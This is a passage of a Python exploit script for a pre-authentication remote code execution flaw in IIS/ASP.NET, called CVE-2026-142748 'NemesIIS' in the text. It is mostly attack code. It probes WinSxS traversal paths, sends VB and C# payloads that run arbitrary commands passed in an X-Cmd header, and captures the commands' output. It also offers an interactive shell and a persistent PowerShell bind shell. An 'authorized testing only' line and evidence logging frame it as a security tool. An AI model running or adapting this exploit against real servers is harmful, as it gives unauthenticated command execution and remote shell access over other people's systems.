        marker = 100000 + secrets.randbelow(900000)   # 6-digit marker, same range as before
    if not 100000 <= marker <= 999999999:
        log("[-] --csharp-marker must be a positive 6-9 digit integer")
        return 2
    command_mode = args.csharp_command_requested
    command_args = None
    if command_mode:
        command = args.command.strip()
        if not command or len(command) > 1024 or not command.isascii():
            log("[-] C# lab command must be 1-1024 ASCII characters")
            return 2
        match = re.match(r"(?is)^cmd(?:\.exe)?\s+/c\s+(.+)$", command)
        user_command = match.group(1) if match else command
        command_args = ("/c echo CS" + str(marker) + " & " + user_command
                        + " & echo CE" + str(marker))
    depths = args.depth or [8]
    if any(depth < 1 or depth > 32 for depth in depths):
        log("[-] C# lab depth must be from 1 through 32")
        return 2
    if page_selector.lower() == "auto" and args.list_paths:
        for name, candidate in csharp_auto_pages():
            for depth in depths:
                print(name + " " + csharp_lab_path(
                    base_path, csharp_lab_segment(marker, command_mode), candidate, depth))
        return 0
    expected = str(marker).encode("ascii")
    evidence_dir = Path(args.evidence_dir).resolve() if args.evidence_dir else None
    evidence = None
    if evidence_dir:
        try:
            evidence_dir.mkdir(parents=True, exist_ok=False)
        except FileExistsError:
            log("[-] evidence directory already exists: %s" % evidence_dir)
            return 2
    discovery = []
    if page_selector.lower() == "auto":
        page, raw_discovery = discover_csharp_page(
            scheme, host, port, host_header, base_path, args.timeout, args.verify)
        discovery = save_csharp_discovery(evidence_dir, raw_discovery)
        if page is None:
            log("[-] no plausible C# system page found by the candidate/missing-file HTTP check")
            if evidence_dir:
                (evidence_dir / "manifest.json").write_text(json.dumps({
                    "created_utc": dt.datetime.now(dt.timezone.utc).isoformat(),
                    "script_sha256": hashlib.sha256(Path(__file__).read_bytes()).hexdigest(),
                    "mode": "csharp-discovery",
                    "target": args.target,
                    "csharp_page_selector": "auto",
                    "csharp_page": None,
                    "discovery_rule": "candidate HTTP 500 and missing-file control HTTP 404; mapping inference only",
                    "discovery": discovery,
                    "attempts": [],
                }, indent=2) + "\n", encoding="utf-8")
            return 1
    log("[*] C# page %s -> %s" % (page_selector, page))
    if page in CSHARP_KNOWN_PAGES.values():
        log("[i] this v4 system page reached C# compilation in the lab's localhost diagnostic; stock-setting execution was not observed")
    elif page_selector.lower() == "auto":
        log("[i] HTTP discovery is a mapping inference; C# compilation is unconfirmed for this version")
    if evidence_dir:
        evidence = {
            "created_utc": dt.datetime.now(dt.timezone.utc).isoformat(),
            "script_sha256": hashlib.sha256(Path(__file__).read_bytes()).hexdigest(),
            "mode": ("csharp-discovery" if args.csharp_discover_only else
                     "csharp-command-lab" if command_mode else "csharp-lab"),
            "target": args.target,
            "csharp_page_selector": page_selector,
            "csharp_page": page,
            "marker": marker,
            "command": args.command if command_mode else None,
            "cmd_arguments": command_args,
            "configuration": {
                "allowDoubleEscaping": True,
                "urlLinePragmas": True,
                "debug": False,
                "ScriptModule-4.0": "removed",
            },
            "configuration_source": "prior successful fixture test; not verified or changed by this client",
            "discovery_rule": "candidate HTTP 500 and missing-file control HTTP 404; mapping inference only",
            "discovery": discovery,
            "attempts": [],
        }
    if args.csharp_discover_only:
        if evidence is not None:
            (evidence_dir / "manifest.json").write_text(
                json.dumps(evidence, indent=2) + "\n", encoding="utf-8")
        print(page)
        return 0
    for depth in depths:
        segment = csharp_lab_segment(marker, command_mode)
        path = csharp_lab_path(base_path, segment, page, depth)
        if args.list_paths:
            print(path)
            continue
        captured_request = []
        try:
            extra = ["X-Cmd: " + command_args] if command_mode else []
            data = send_request(scheme, host, port, host_header, path, extra,
                                args.timeout, args.verify, request_sink=captured_request)
        except OSError as error:
            log("[csharp] depth %d: %s" % (depth, error))
            if evidence is not None:
                entry = {"depth": depth, "parents": csharp_parent_count(page, depth),
                         "path": path, "error": str(error)}
                if captured_request:
                    index = len(evidence["attempts"]) + 1
                    request_name = "request-%02d.bin" % index
                    request = captured_request[0]
                    (evidence_dir / request_name).write_bytes(request)
                    entry.update(request_file=request_name,
                                 request_sha256=hashlib.sha256(request).hexdigest())
                evidence["attempts"].append(entry)
                (evidence_dir / "manifest.json").write_text(
                    json.dumps(evidence, indent=2) + "\n", encoding="utf-8")
            continue
        status, headers, body = parse_response(data)
        start = ("CS" + str(marker)).encode("ascii")
        end = ("CE" + str(marker)).encode("ascii")
        command_output = None
        if command_mode and status == 200:
            begin = body.find(start)
            finish = body.find(end, begin + len(start)) if begin >= 0 else -1
            if finish > begin + len(start):
                command_output = body[begin + len(start):finish]
        matched = (command_output is not None if command_mode
                   else status == 200 and body == expected)
        if evidence is not None:
            index = len(evidence["attempts"]) + 1
            request = captured_request[0]
            request_name = "request-%02d.bin" % index
            response_name = "response-%02d.bin" % index
            (evidence_dir / request_name).write_bytes(request)
            (evidence_dir / response_name).write_bytes(data)
            evidence["attempts"].append({
                "depth": depth, "parents": csharp_parent_count(page, depth),
                "path": path, "status": status,
                "body_exact_marker": status == 200 and body == expected,
                "framed_command_output": command_output is not None if command_mode else None,
                "request_file": request_name,
                "request_sha256": hashlib.sha256(request).hexdigest(),
                "response_file": response_name,
                "response_sha256": hashlib.sha256(data).hexdigest(),
            })
            (evidence_dir / "manifest.json").write_text(
                json.dumps(evidence, indent=2) + "\n", encoding="utf-8")
        log("[csharp] depth %d status=%d body_bytes=%d" % (depth, status, len(body)))
        if args.full:
            log(data[:1600].decode("latin-1", "replace").replace("\r\n", "\n"))
        if command_output is not None:
            log("[+] C# command returned framed stdout")
            sys.stdout.write(decode_output(command_output).rstrip() + "\n")
            return 0
        if not command_mode and matched:
            log("[+] C# marker executed; exact HTTP body matched")
            print(marker)
            return 0
        text = decode_output(body)
        if status == 404:
            log("[i] inspect the IIS substatus; 404.11 means double escaping was blocked")
        elif "CS1560" in text:
            log("[i] C# rejected a physical #line filename; check urlLinePragmas")
        elif "Cannot use a leading .." in text:
            log("[i] a later PathInfo check stopped the page before its method ran")
        elif status == 500:
            log("[i] compilation or later ASP.NET processing failed; use --full for details")
        elif status == 200:
            log("[i] ordinary page output is not proof of C# marker execution")
    if args.list_paths:
        return 0
    log("[-] no C# command or marker response matched")
    return 1


def attempt(args, scheme, host, port, host_header, base_path, segment, depth, winsxs, command):
    path = carrier_path(base_path, segment, winsxs, depth)
    extra = []
    if command and not args.inline:
        extra.append("X-Cmd: " + command)
    return send_request(scheme, host, port, host_header, path, extra, args.timeout, args.verify)


def main():
    parser = argparse.ArgumentParser(
        description="CVE-2026-142748 (NemesIIS) pre-auth RCE: probe the WinSxS corpus, "
                    "then execute a command and return its stdout. Authorized testing only.")
    parser.add_argument("--target", required=True, help="http(s)://host[:port][/app]")
    parser.add_argument("--mode", choices=("vb", "csharp-lab"), default="vb",
                        help="VB PoC (default) or conditional C# numeric-marker lab check")
    parser.add_argument("--csharp-page",
                        help="C# lab only: auto, wsdl64 (default), wsdl32, or drive-root-relative /path/page.aspx")
    parser.add_argument("--csharp-discover-only", action="store_true",
                        help="C# lab only: probe known Framework versions and print a plausible page; no code payload")
    parser.add_argument("--csharp-marker", type=int,
                        help="C# lab only: 6-9 digit response marker (random by default)")
    parser.add_argument("--evidence-dir",
                        help="C# lab only: new directory for raw HTTP and SHA-256 manifest")
    parser.add_argument("--command", default="whoami",
                        help="VB command, or explicit C# lab command; use 'cmd /c ...' for shell builtins")
    parser.add_argument("--winsxs", action="append", help="explicit WinSxS component name(s)")
    parser.add_argument("--depth", action="append", type=int, help="traversal depth (repeatable; default 8,16)")
    parser.add_argument("--timeout", type=float, default=15.0, help="socket timeout in seconds")
    parser.add_argument("--direct", action="store_true",
                        help="skip the probe and use a body sentinel")
    parser.add_argument("--shell", action="store_true",
                        help="interactive shell (one fresh request per command, tracked cwd)")
    parser.add_argument("--persistent", action="store_true",
                        help="stage a stateful bind shell (PowerShell TCP listener) for an instant shell")
    parser.add_argument("--bind-port", type=int, default=9001,
                        help="persistent bind-shell port (default 9001)")
    parser.add_argument("--inline", action="store_true",
                        help="put a short slash-free command in the URL segment")
    parser.add_argument("--list-paths", action="store_true", help="print request paths and exit")
    parser.add_argument("--full", action="store_true", help="print status/headers/body per attempt")
    parser.add_argument("--verify", action="store_true", help="verify TLS certificates")
    parser.add_argument("--no-banner", action="store_true", help="suppress the ASCII banner")
    parser.add_argument("--no-color", action="store_true", help="disable ANSI colors in the banner")
    args = parser.parse_args()

    args.csharp_command_requested = any(
        arg == "--command" or arg.startswith("--command=") for arg in sys.argv[1:])

    if args.mode == "csharp-lab":
        vb_flags = ("--winsxs", "--shell", "--persistent", "--inline",
                    "--direct", "--bind-port")
        if (args.winsxs or args.shell or args.persistent or args.inline or args.direct
                or any(arg == flag or arg.startswith(flag + "=")
                       for arg in sys.argv[1:] for flag in vb_flags)):
            parser.error("VB command, WinSxS, and shell options cannot be used in C# lab mode")
        if args.csharp_discover_only and args.csharp_page and args.csharp_page.lower() != "auto":
            parser.error("--csharp-discover-only requires --csharp-page auto or no page option")
        if args.csharp_discover_only and (args.csharp_command_requested or args.list_paths):
            parser.error("--csharp-discover-only cannot combine with --command or --list-paths")
    elif any(value is not None for value in (
            args.csharp_page, args.csharp_marker, args.evidence_dir)) or args.csharp_discover_only:
        parser.error("C# page, marker, and evidence options require --mode csharp-lab")
    if args.mode == "csharp-lab" and args.list_paths and args.evidence_dir:
        parser.error("--evidence-dir cannot be used with --list-paths")

    global LOG_COLOR
    LOG_COLOR = _use_color(args.no_color)

    if not args.no_banner:
        print_banner(args.no_color)

    if "\r" in args.command or "\n" in args.command:
        raise SystemExit("the command may not contain CR/LF (header injection)")
    if args.inline and any(ch in args.command for ch in (LQ, RQ, '"')):
        raise SystemExit("inline commands may not contain quote characters")

    scheme, host, port, host_header, base_path = parse_target(args.target)
    if args.mode == "csharp-lab":
        return run_csharp_lab(args, scheme, host, port, host_header, base_path)
    candidates = args.winsxs or CORPUS
    depths = args.depth or [8, 16]
    log("[*] target %s://%s:%d base='%s' candidates=%d" % (scheme, host, port, base_path, len(candidates)))

    if args.list_paths:
        probe = vb_payload("probe", "deadbeef")
        for winsxs in candidates:
            for depth in depths:
                segment = encode_segment("AAAA" + probe)
                print(carrier_path(base_path, segment, winsxs, depth))
        return

    confirmed = None
    consecutive_400 = consecutive_403 = 0
    compile_signal = b""

    if not args.direct:
        for depth in depths:
            for winsxs in candidates:
                uniq = token(8)
                marker = nonce()
                payload = vb_payload("probe", marker)
                segment = encode_segment(uniq + payload)
                try:
                    data = attempt(args, scheme, host, port, host_header, base_path,
                                   segment, depth, winsxs, "")
                except OSError as error:
                    log("[probe] %s d=%d: %s" % (winsxs, depth, error))
                    continue
                status, headers, body = parse_response(data)
                if args.full:
                    log("[probe] %s d=%d status=%d len=%d" % (winsxs, depth, status, len(body)))
                    if body:
                        log(body[:600].decode("latin-1", "replace").replace("\r\n", "\n"))
                if headers.get("x-nemesiis", "").strip() == marker:
                    confirmed = (winsxs, depth)
                    break
                if status == 400:
                    consecutive_400 += 1
                    consecutive_403 = 0
                elif status == 403:
                    consecutive_403 += 1
                    consecutive_400 = 0
                else:
                    consecutive_400 = consecutive_403 = 0
                if status == 500 and body and not compile_signal:
                    compile_signal = body
                if consecutive_400 >= 2 or consecutive_403 >= 3:
                    break
            if confirmed or consecutive_400 >= 2 or consecutive_403 >= 3:
                break

    if confirmed:
        log("[+] code execution confirmed: winsxs=%s depth=%d" % confirmed)
    elif not args.direct:
        log("[-] marker payload did not execute on any candidate")
        if compile_signal:
            log("[i] a 500 response indicates a compilation path was reached; first 600 bytes:")
            log(compile_signal[:600].decode("latin-1", "replace").replace("\r\n", "\n"))
        log("[i] patched (400), C# default language, missing page, or a normalising front end are all possible")
        return 1

    if args.shell:
        if confirmed:
            shell_winsxs, shell_depth = confirmed
        elif args.direct and args.winsxs:
            shell_winsxs, shell_depth = args.winsxs[0], depths[0]
        else:
            log("[-] --shell needs a confirmed target, or --direct with --winsxs")
            return 1
        if args.persistent:
            sock = stage_persistent(args, scheme, host, port, host_header, base_path,
                                    shell_winsxs, shell_depth, args.bind_port)
            if sock:
                return persistent_shell(args, sock, host, args.bind_port)
            log("[!] persistent stage failed; falling back to the per-request shell")
        return interactive_shell(args, scheme, host, port, host_header, base_path,
                                 shell_winsxs, shell_depth)

    attempts = [confirmed] if confirmed else [(w, d) for d in depths for w in candidates]
    sentinel_run = not confirmed

    for winsxs, depth in attempts:
        for _try in range(3):
            uniq = token(8)
            mark = nonce()
            command = args.command
            if sentinel_run:
                command = "cmd /c echo NEMESIIS-" + mark + " & " + command
            mode = "inline" if args.inline else "header"
            payload = vb_payload(mode, command=command)
            segment = encode_segment(uniq + payload)
            if len(uniq + payload) > 255:
                log("[!] decoded segment is %d chars, over the 255 limit; skipping %s depth %d"
                    % (len(uniq + payload), winsxs, depth))
                continue
            try:
                data = attempt(args, scheme, host, port, host_header, base_path,
                               segment, depth, winsxs, command)
            except OSError as error:
                log("[exec] %s d=%d: %s" % (winsxs, depth, error))
                continue
            status, headers, body = parse_response(data)
            if args.full:
                log("[exec] %s d=%d status=%d len=%d" % (winsxs, depth, status, len(body)))
                log(data[:1200].decode("latin-1", "replace").replace("\r\n", "\n"))
            if sentinel_run and ("NEMESIIS-" + mark).encode() not in body:
                log("[exec] %s d=%d no sentinel (status %d)" % (winsxs, depth, status))
                continue
            if status == 200 or body:
                text = decode_output(body)
                if sentinel_run:
                    text = re.sub(r"(?m)^NEMESIIS-" + re.escape(mark) + r"\s*", "", text)
                log("[+] command executed on %s (depth %d, status %d)" % (winsxs, depth, status))
                sys.stdout.write(text.rstrip() + "\n")
                return 0
    log("[-] command payload did not return output")
    log("[i] a 400 from IIS with a bare 'Bad Request' is the patched-build answer; 'Invalid URL' is HTTP.sys")
    return 1


if __name__ == "__main__":
    try:
        sys.exit(main())
    except KeyboardInterrupt:
        sys.exit(130)
    except BrokenPipeError:
        # Avoid "Exception ignored" traceback when stdout closes early (e.g. | head).
        devnull = os.open(os.devnull, os.O_WRONLY)
        os.dup2(devnull, sys.stdout.fileno())
        sys.exit(0)
    except ValueError as error:
        sys.exit(str(error))
